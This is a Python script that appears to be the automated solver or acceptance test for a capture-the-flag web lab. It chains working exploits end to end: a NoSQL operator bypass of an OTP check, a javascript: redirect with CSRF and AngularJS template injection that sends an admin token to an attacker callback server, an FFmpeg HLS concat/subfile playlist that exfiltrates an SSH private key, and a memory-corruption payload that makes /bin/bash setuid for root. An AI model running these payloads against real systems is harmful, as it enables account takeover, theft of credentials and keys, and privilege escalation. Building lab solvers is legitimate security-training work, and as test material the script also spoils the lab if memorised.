#!/usr/bin/env python3
import argparse
import http.server
import io
import json
import os
import re
import socket
import subprocess
import struct
import tempfile
import threading
import time
import urllib.parse
from pathlib import Path

import paramiko
import requests
from playwright.sync_api import sync_playwright

API = "http://internal-api.graph.ttp"
SPA = "http://internal.graph.ttp"
PUBLIC = "http://graph.ttp"
CALLBACK_HOST = "attacker"
CALLBACK_PORT = 8088
MANIFEST = json.loads(Path("/opt/test/manifest.json").read_text())["flags"]


def require(condition, message):
    if not condition:
        raise AssertionError(message)


class CallbackState:
    def __init__(self):
        self.token = None
        self.token_event = threading.Event()
        self.csrf_event = threading.Event()
        self.csrf_body = None
        self.header_count = 0
        self.next_upload_event = threading.Event()
        self.line_event = threading.Event()
        self.lines = ["-----BEGIN OPENSSH PRIVATE KEY-----"]
        self.lock = threading.Lock()

    def key_text(self):
        return "\n".join(self.lines) + "\n-----END OPENSSH PRIVATE KEY-----\n"


class CallbackHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, _format, *_args):
        return

    def _send(self, body, content_type="text/plain", status=200):
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if body:
            self.wfile.write(body)

    def do_GET(self):
        if self.path == "/csrf.js":
            with self.server.state.lock:
                self.server.state.csrf_event.set()
            self._send(self.server.state.csrf_body or b"", "application/javascript")
            return

        if self.path.startswith("/token?"):
            parsed = urllib.parse.urlsplit(self.path)
            values = urllib.parse.parse_qs(parsed.query)
            token = values.get("token", [""])[0]
            with self.server.state.lock:
                self.server.state.token = token
                self.server.state.token_event.set()
            self._send(b"", status=204)
            return

        if self.path.startswith("/header.m3u8"):
            with self.server.state.lock:
                if self.server.state.header_count < 2:
                    self.server.state.header_count += 1
                    body = (
                        "#EXTM3U\n"
                        "#EXT-X-MEDIA-SEQUENCE:0\n"
                        "#EXTINF:,\n"
                        f"http://{CALLBACK_HOST}:{CALLBACK_PORT}/?d="
                    ).encode()
                else:
                    self.server.state.header_count = 0
                    self.server.state.next_upload_event.set()
                    body = b""
            self._send(body, "application/vnd.apple.mpegurl")
            return

        if self.path.startswith("/?d="):
            parsed = urllib.parse.urlsplit(self.path)
            values = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
            data = values.get("d", [""])[0].replace(" ", "+").strip()
            if data:
                with self.server.state.lock:
                    self.server.state.lines.append(data)
                    self.server.state.line_event.set()
            self._send(b"")
            return

        self._send(b"not found\n", status=404)

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "*")
        self.end_headers()


class CallbackServer:
    def __init__(self, state):
        self.httpd = http.server.ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), CallbackHandler)
        self.httpd.state = state
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    def start(self):
        self.thread.start()

    def close(self):
        self.httpd.shutdown()
        self.httpd.server_close()


def wait_for_http(url, timeout=60):
    deadline = time.time() + timeout
    last_error = None
    while time.time() < deadline:
        try:
            response = requests.get(url, timeout=3)
            if response.status_code == 200:
                return response
        except Exception as error:
            last_error = error
        time.sleep(1)
    raise AssertionError("Target did not become reachable: " + str(last_error))


def upload_hls_playlist(page, offset):
    playlist = (
        "#EXTM3U\n"
        "#EXT-X-MEDIA-SEQUENCE:0\n"
        "#EXTINF:10.0,\n"
        f"concat:http://{CALLBACK_HOST}:{CALLBACK_PORT}/header.m3u8"
        f"|subfile,,start,{offset},end,10000,,:/home/user/.ssh/id_rsa\n"
        "#EXT-X-ENDLIST\n"
    )
    with tempfile.NamedTemporaryFile("wb", suffix=".avi", delete=False) as video:
        video.write(playlist.encode())
        filename = video.name
    try:
        with page.expect_response(
            lambda response: response.url.endswith("/admin/video/upload") and response.request.method == "POST",
            timeout=20000
        ) as response_info:
            page.locator("#media-file").set_input_files(filename)
            page.get_by_role("button", name="Upload media").click()
        response = response_info.value
        require(response.status == 202, "Admin media upload did not enter the real processing queue")
    finally:
        Path(filename).unlink(missing_ok=True)


def try_parse_ed25519_key(state):
    text = state.key_text()
    try:
        return paramiko.Ed25519Key.from_private_key(io.StringIO(text))
    except Exception:
        return None


def recv_until(channel, marker, timeout=10):
    buffer = b""
    deadline = time.time() + timeout
    while marker not in buffer and time.time() < deadline:
        if channel.recv_ready():
            chunk = channel.recv(4096)
            if not chunk:
                break
            buffer += chunk
        else:
            time.sleep(0.05)
    if marker not in buffer:
        raise AssertionError("Nreport did not reach expected prompt: " + repr(marker))
    return buffer


def verify_direct_ip_registration(email):
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(
            headless=True,
            executable_path=os.environ.get("PLAYWRIGHT_CHROMIUM_EXECUTABLE", "/usr/bin/chromium"),
            args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"]
        )
        page = browser.new_page()
        page.goto(SPA + "/register", wait_until="domcontentloaded")
        page.locator("#reg-email").wait_for(timeout=15000)
        page.locator("#reg-email").fill(email)
        with page.expect_response(
            lambda response: response.url == API + "/api/code" and response.request.method == "POST"
        ):
            page.get_by_role("button", name="Send verification code").click()
        require("Code sent" in page.locator("body").inner_text(),
                "Direct-IP registration page could not request an OTP")
        browser.close()


def main():
    global API, SPA, PUBLIC
    parser = argparse.ArgumentParser()
    parser.add_argument("--through", choices=("account", "admin_console", "user", "root"), default="root")
    args = parser.parse_args()
    if args.through == "account":
        target_ip = socket.gethostbyname("graph.ttp")
        API = SPA = PUBLIC = "http://" + target_ip
    flags = MANIFEST
    require(set(flags) == {"account", "admin_console", "user", "root"}, "Manifest keys are incorrect")
    for name, value in flags.items():
        require(re.fullmatch(r"TTP\{[a-z2-7]{16}\}", value) is not None, "Manifest Flag format is invalid: " + name)

    callback_state = CallbackState()
    callback_server = CallbackServer(callback_state)
    callback_server.start()

    try:
        # Public portal and real GraphQL introspection.
        wait_for_http(PUBLIC + "/")
        for internal_port in (27017, 8080, 9851):
            try:
                probe = socket.create_connection(("graph.ttp", internal_port), timeout=1.5)
                probe.close()
                raise AssertionError("Internal service unexpectedly reachable directly: " + str(internal_port))
            except OSError:
                pass
        introspection = requests.post(API + "/graphql", json={
            "query": "query Schema { __schema { queryType { name } mutationType { name } } }"
        }, timeout=10).json()
        require("errors" not in introspection, "GraphQL introspection failed")
        require(introspection["data"]["__schema"]["queryType"]["name"] == "Query", "GraphQL Query type missing")

        anonymous_admin = requests.get(API + "/api/admin/overview", timeout=10)
        require(anonymous_admin.status_code == 401, "Anonymous access unexpectedly reached the Admin Console API")
        invalid_admin = requests.post(API + "/api/admin/session", json={"adminToken": "0" * 48}, timeout=10)
        require(invalid_admin.status_code == 401, "Invalid adminToken unexpectedly created an administrator session")
        invalid_upload = requests.post(API + "/admin/video/upload", headers={"admintoken": "0" * 48}, timeout=10)
        require(invalid_upload.status_code == 401, "Invalid adminToken unexpectedly reached the media upload handler")


        # Complete the real registration flow, then test an ordinary invalid
        # OTP followed by the native MongoDB operator-object verification flaw.
        email = "student@graph.ttp"
        username = "student"
        password = "GraphLab!2026-Student"
        code_response = requests.post(API + "/api/code", json={"email": email}, timeout=10).json()
        require(code_response.get("result") == "Code sent", "OTP request failed")
        invalid = requests.post(API + "/api/verify", json={"email": email, "code": "wrong-code"}, timeout=10).json()
        require(invalid.get("result") == "Invalid Code", "Ordinary invalid OTP control did not reject")
        bypass = requests.post(API + "/api/verify", json={
            "email": email,
            "code": {"$ne": "not-the-issued-code"}
        }, timeout=10).json()
        require(bypass.get("result") == "Email verified", "NoSQL OTP operator behavior did not verify the account")
        registered = requests.post(API + "/api/register", json={
            "email": email,
            "username": username,
            "password": password,
            "confirmPassword": password
        }, timeout=10).json()
        require(registered.get("result") == "Registration complete", "Registration failed after OTP verification")

        with sync_playwright() as playwright:
            browser = playwright.chromium.launch(
                headless=True,
                executable_path=os.environ.get("PLAYWRIGHT_CHROMIUM_EXECUTABLE", "/usr/bin/chromium"),
                args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"]
            )
            context = browser.new_context()
            page = context.new_page()
            if args.through == "account":
                page.goto(SPA + "/register", wait_until="domcontentloaded")
                page.locator("#reg-email").wait_for(timeout=15000)
                page.locator("#reg-email").fill(email)
                with page.expect_response(lambda response: response.url == API + "/api/code" and response.request.method == "POST"):
                    page.get_by_role("button", name="Send verification code").click()
                require("Code sent" in page.locator("body").inner_text(), "Direct-IP registration page could not request an OTP")
            page.goto(SPA + "/login", wait_until="domcontentloaded")
            page.locator("#email").fill(email)
            page.locator("#password").fill(password)
            page.locator("#login-submit").click()
            page.wait_for_url("**/dashboard", timeout=20000)

            inbox = page.evaluate("""async (api) => {
              const r = await fetch(api + '/graphql', {
                method: 'POST', credentials: 'include',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({query:'query { inbox { id text } }'})
              });
              return r.json();
            }""", API)
            require(flags["account"] in json.dumps(inbox), "Account Flag was not present in the private Inbox")
            if args.through == "account":
                print("[PASS] Account Registration completed from a clean target")
                browser.close()
                return

            me = page.evaluate("""async () => {
              const r = await fetch('http://internal-api.graph.ttp/graphql', {
                method: 'POST', credentials: 'include',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({query:'query { me { admin adminToken } }'})
              });
              return r.json();
            }""")
            require("errors" not in me and me["data"]["me"]["admin"] is False and me["data"]["me"]["adminToken"] is None,
                    "A normal user received administrator authorization data")


            tasks = page.evaluate("""async () => {
              const r = await fetch('http://internal-api.graph.ttp/graphql', {
                method: 'POST', credentials: 'include',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({
                  query:'query Tasks($username:String!){tasks(username:$username){Assignedto}}',
                  variables:{username:'larry'}
                })
              });
              return r.json();
            }""")
            require("errors" not in tasks and tasks["data"]["tasks"], "Could not discover the review user's task record")

            missing_tasks = page.evaluate("""async () => {
              const r = await fetch('http://internal-api.graph.ttp/graphql', {
                method: 'POST', credentials: 'include',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({
                  query:'query Tasks($username:String!){tasks(username:$username){Assignedto}}',
                  variables:{username:'__no_such_user__'}
                })
              });
              return r.json();
            }""")
            require("errors" not in missing_tasks and missing_tasks["data"]["tasks"] == [],
                    "GraphQL task enumeration returned records for a nonexistent user")

            victim_id = tasks["data"]["tasks"][0]["Assignedto"]

            csti = "{{constructor.constructor('fetch(\\\"http://" + CALLBACK_HOST + ":" + str(CALLBACK_PORT) + "/token?token=\\\"+encodeURIComponent(localStorage.getItem(\\\"adminToken\\\")),{mode:\\\"no-cors\\\"})')()}}"
            csrf_body = {
                "variables": {
                    "newusername": "larry",
                    "id": victim_id,
                    "firstname": "Larry",
                    "lastname": csti
                },
                "query": "mutation Update($newusername:String!,$id:ID!,$firstname:String!,$lastname:String!){update(newusername:$newusername,id:$id,firstname:$firstname,lastname:$lastname){__typename}}"
            }
            callback_state.csrf_body = (
                "var xhr=new XMLHttpRequest();" +
                "xhr.open('POST','http://internal-api.graph.ttp/graphql',true);" +
                "xhr.withCredentials=true;" +
                "xhr.setRequestHeader('Content-Type','text/plain');" +
                "xhr.send(" + json.dumps(json.dumps(csrf_body, separators=(",", ":"))) + ");"
            ).encode()

            redirect_js = "javascript:document.write('<script src=\\\"http://" + CALLBACK_HOST + ":" + str(CALLBACK_PORT) + "/csrf.js\\\"><\\/script>')"
            malicious_link = PUBLIC + "/?redirect=" + urllib.parse.quote(redirect_js, safe=":")
            sent = page.evaluate("""async ({link}) => {
              const r = await fetch('http://internal-api.graph.ttp/graphql', {
                method: 'POST', credentials: 'include',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({
                  query:'mutation Send($to:String!,$text:String!){sendMessage(to:$to,text:$text){id}}',
                  variables:{to:'larry@graph.ttp',text:link}
                })
              });
              return r.json();
            }""", {"link": malicious_link})
            require("errors" not in sent, "Could not submit the review message")

            require(callback_state.csrf_event.wait(45), "Administrator browser did not load the supplied review link")
            require(callback_state.token_event.wait(45), "AngularJS profile rendering did not expose the dynamic administrator credential")
            admin_token = callback_state.token
            require(re.fullmatch(r"[a-f0-9]{48}", admin_token or "") is not None, "Recovered adminToken format is invalid")
            require(admin_token not in flags.values(), "A dynamic credential was incorrectly reused as a Flag")

            # Use the stolen credential through the actual Admin Sign-in page,
            # then read the fixed Flag from the real management UI.
            page.goto(SPA + "/admin-signin", wait_until="domcontentloaded")
            page.locator("#admin-token").fill(admin_token)
            page.locator("#admin-signin-submit").click()
            page.wait_for_url("**/admin", timeout=15000)
            page.goto(SPA + "/admin/notices", wait_until="domcontentloaded")
            notice = page.locator('[data-notice-title="Operations Review"]')
            notice.wait_for(timeout=15000)
            notice_text = notice.first.inner_text()
            require(flags["admin_console"] in notice_text, "Admin Console private notice did not contain the fixed release Flag")
            if args.through == "admin_console":
                print("[PASS] Operations Review completed from a clean target")
                browser.close()
                return
            print("[PASS] account registration, private Inbox Flag, NoSQL OTP bypass and GraphQL introspection")
            print("[PASS] redirect/XSS + CSRF + AngularJS CSTI recovered a dynamic adminToken")
            print("[PASS] Admin Sign-in and Admin Console frontend returned the fixed admin_console Flag")

            # The malicious nested playlist is a file-read transport, not a valid video.
            # FFmpeg may exit nonzero after the callback receives key bytes; successful
            # reconstruction and real SSH authentication are the acceptance criteria.
            # The actual source chain uses FFmpeg concat + subfile protocols.
            # Read the private key one line at a time through the HLS upload path.
            page.goto(SPA + "/admin/media", wait_until="domcontentloaded")
            offset = len(callback_state.lines[0]) + 1
            private_key = None
            for _attempt in range(12):
                callback_state.next_upload_event.clear()
                before = len(callback_state.lines)
                upload_hls_playlist(page, offset)
                require(
                    callback_state.next_upload_event.wait(45),
                    "FFmpeg did not complete the HLS concat/subfile read cycle"
                )
                deadline = time.time() + 5
                while len(callback_state.lines) <= before and time.time() < deadline:
                    time.sleep(0.1)
                private_key = try_parse_ed25519_key(callback_state)
                if private_key:
                    break
                offset = len("\n".join(callback_state.lines)) + 1

            require(private_key is not None, "Could not reconstruct the SSH private key from FFmpeg HLS output")

            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(
                hostname="graph.ttp",
                port=22,
                username="user",
                pkey=private_key,
                allow_agent=False,
                look_for_keys=False,
                timeout=15,
                banner_timeout=15,
                auth_timeout=15
            )
            _stdin, stdout, _stderr = ssh.exec_command("cat /home/user/user.txt")
            user_flag = stdout.read().decode().strip()
            require(user_flag == flags["user"], "SSH user Flag did not match the release Manifest")
            if args.through == "user":
                print("[PASS] Media Processing completed from a clean target")
                ssh.close()
                browser.close()
                return
            print("[PASS] real FFmpeg concat/subfile HLS path disclosed the SSH key and SSH returned the User Flag")

            # Analyze the compiled target ELF and exploit its unchecked message
            # index over an SSH-forwarded loopback connection.
            sftp = ssh.open_sftp()
            local_binary = "/tmp/nreport"
            sftp.get("/usr/local/bin/Nreport/nreport", local_binary)
            sftp.close()
            symbols = subprocess.check_output(["nm", "-an", local_binary], text=True)
            state_line = next((line for line in symbols.splitlines() if line.rstrip().endswith(" state")), None)
            require(state_line is not None, "Nreport state symbol was not available for analysis")
            state_address = int(state_line.split()[0], 16)
            command_address = state_address + (12 * 8) + 40

            transport = ssh.get_transport()
            channel = transport.open_channel(
                "direct-tcpip",
                ("127.0.0.1", 9851),
                ("127.0.0.1", 0)
            )
            recv_until(channel, b"Enter Your Token: ")
            channel.sendall(b"aaaxxxxxxaxxxs\n")
            recv_until(channel, b"Enter Name: ")
            name_payload = b"ogrf" + (b"\x00" * 4) + struct.pack("<Q", command_address)
            channel.sendall(name_payload + b"\n")
            recv_until(channel, b"> ")
            channel.sendall(b"1\n")
            recv_until(channel, b"Message Title: ")
            channel.sendall(b"stage-one\n")
            recv_until(channel, b"Message: ")
            channel.sendall(b"report\n")
            recv_until(channel, b"> ")
            channel.sendall(b"3\n")
            recv_until(channel, b"Enter number to edit: ")
            channel.sendall(b"13\n")
            recv_until(channel, b"Message Title: ")
            channel.sendall(b"chmod 4755 /bin/bash\n")
            recv_until(channel, b"Message: ")
            channel.sendall(b"overwrite\n")
            recv_until(channel, b"> ")
            channel.sendall(b"5\n")
            time.sleep(1.5)
            channel.close()

            _stdin, stdout, stderr = ssh.exec_command("bash -p -c 'id -u; cat /root/root.txt'")
            root_output = stdout.read().decode().strip().splitlines()
            root_error = stderr.read().decode(errors="replace")
            require(root_output and root_output[0] == "0", "Nreport did not produce a target UID 0 shell: " + root_error[:160])
            require(len(root_output) > 1 and root_output[1] == flags["root"], "Root Flag did not match the release Manifest")
            print("[PASS] Nreport memory-corruption path produced target UID 0 and the Root Flag")
            ssh.close()
            browser.close()

        print("[PASS] all four independent Flag objectives match release 0.1.0")
    finally:
        callback_server.close()


if __name__ == "__main__":
    main()
